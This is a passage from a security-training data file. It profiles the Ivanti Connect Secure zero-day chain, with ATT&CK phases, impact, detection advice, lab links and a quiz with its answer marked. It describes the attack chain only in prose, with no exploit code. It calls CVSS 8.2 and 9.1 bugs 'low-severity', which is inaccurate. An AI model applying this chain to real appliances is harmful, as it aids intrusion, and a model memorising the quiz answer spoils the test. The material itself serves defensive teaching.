      { phase: "1 · Reconnaissance", tactic: "Reconnaissance", technique: "Internet-wide scanning for VPN appliances", attackId: "T1595.002", detail: "Fingerprinting exposed Ivanti Connect Secure admin interfaces — the perimeter's front door itself." },
      { phase: "2 · Auth Bypass", tactic: "Initial Access", technique: "Exploit Public-Facing Application — authentication bypass", attackId: "T1190", detail: "CVE-2023-46805: a flaw in the web component let attackers reach protected API paths without authentication." },
      { phase: "3 · Code Execution", tactic: "Execution", technique: "SSRF → command injection (CVE-2024-21887)", attackId: "T1203 / T1210", detail: "Chained to the SSRF/command-injection flaw in the API, the two bugs compose into unauthenticated RCE on the appliance." },
      { phase: "4 · Persistence + Stealth", tactic: "Persistence / Defense Evasion", technique: "Web shell + modified appliance internals", attackId: "T1505.003 / T1565", detail: "UNC5221 planted web shells and patched binaries INSIDE the appliance so that even full factory reset guidance had to be revised — integrity checks initially missed tampering." },
      { phase: "5 · Credential Harvest", tactic: "Credential Access", technique: "Harvest VPN credentials from appliance", attackId: "T1552 / T1003", detail: "Appliances terminate employee TLS sessions — perfect MITM posts: session cookies and passwords were harvested for downstream access." },
      { phase: "6 · Lateral Movement", tactic: "Lateral Movement", technique: "Valid accounts into internal networks", attackId: "T1078 / T1021", detail: "Harvested credentials powered pivots into internal networks — the perimeter device became the beachhead." },
    ],
    impact:
      "Thousands of appliances exploited globally; CISA ED 24-01 forced federal agencies offline mid-remediation; Ivanti's stock and trust took repeated hits as further flaws (including a then-unpatched VPN zero-day noted in ED 24-01's wake) kept the crisis alive for months. The incident set the template for edge-appliance crisis response: assume compromise, isolate, rebuild from trusted images.",
    detection: [
      "Edge appliances are high-value single points of failure: inventory them, watch vendor advisories, and demand rapid patch SLAs — the perimeter device is the juiciest target on your network.",
      "Chained low-severity bugs (8.2 + 9.1 CVSS here) compose into critical RCE — risk-rank by chain potential, not single CVE scores.",
      "Outbound connections FROM your VPN appliance are a red flag: perimeter devices should egress to almost nothing; alert on unexpected destinations.",
      "Assume-compromise doctrine: after 0-day disclosure on an edge device, run vendor integrity checks, review egress logs, and rebuild from clean images rather than trusting in-place patching.",
      "Harvested session cookies/credentials from an appliance demand enterprise-wide session invalidation and rotation — scope the blast radius beyond the device itself.",
    ],
    trainLinks: [
      { label: "Fire the chained request yourself — HTTP Repeater", href: "/workbenches/repeater" },
      { label: "Perimeter scanning tradecraft — Shell Range", href: "/workbenches/terminal" },
      { label: "Hunt the appliance beacon — Purple Studio", href: "/workbenches/purple" },
    ],
    learnLinks: [
      { code: "NET-301", title: "Recon & Scanning", href: "/academy/network-and-ad/NET-301" },
      { code: "WEB-402", title: "Injection Attacks: SQLi & Command", href: "/academy/web-exploitation/WEB-402" },
      { code: "NET-304", title: "Post-Exploitation & C2 Fundamentals", href: "/academy/network-and-ad/NET-304" },
      { code: "PUR-503", title: "Sigma, KQL & Hunting Queries", href: "/academy/purple-ops/PUR-503" },
    ],
    sources: [
      { label: "Volexity — Active Exploitation of Two Zero-Day Vulnerabilities in Ivanti Connect Secure VPN", url: "https://www.volexity.com/blog/2024/01/10/active-exploitation-of-two-zero-day-vulnerabilities-in-ivanti-connect-secure-vpn" },
      { label: "Volexity — Ivanti Connect Secure VPN Exploitation Goes Global", url: "https://www.volexity.com/blog/2024/01/15/ivanti-connect-secure-vpn-exploitation-goes-global" },
    ],
    tags: ["VPN", "zero-day chain", "auth bypass", "SSRF", "web shell", "CISA ED 24-01", "edge appliance"],
    quiz: {
      question: "Why is compromising a VPN appliance MORE damaging than compromising a typical web server?",
      options: [
        "VPN appliances have faster CPUs for cryptomining",
        "The appliance is trusted by design: it holds employee session traffic (credentials/cookies) AND has a network foothold on BOTH sides of the perimeter — perfect for stealthy persistence and MITM",
        "VPN appliances cannot run antivirus, so malware is undetectable",
        "Insurance never covers VPN appliance breaches",
      ],
      answer: 1,
      explain:
        "An edge VPN device is a trust chokepoint: it terminates encrypted employee traffic (harvest gold), sits inside your network (already past the firewall), and its processes are expected to talk to everything (blends in). UNC5221 planted web shells inside appliance internals — the device designed to stop attackers became their listening post. When you assess a company, edge appliances deserve top-of-list scrutiny, exactly as the VAPT Simulator teaches.",
    },
  },
];
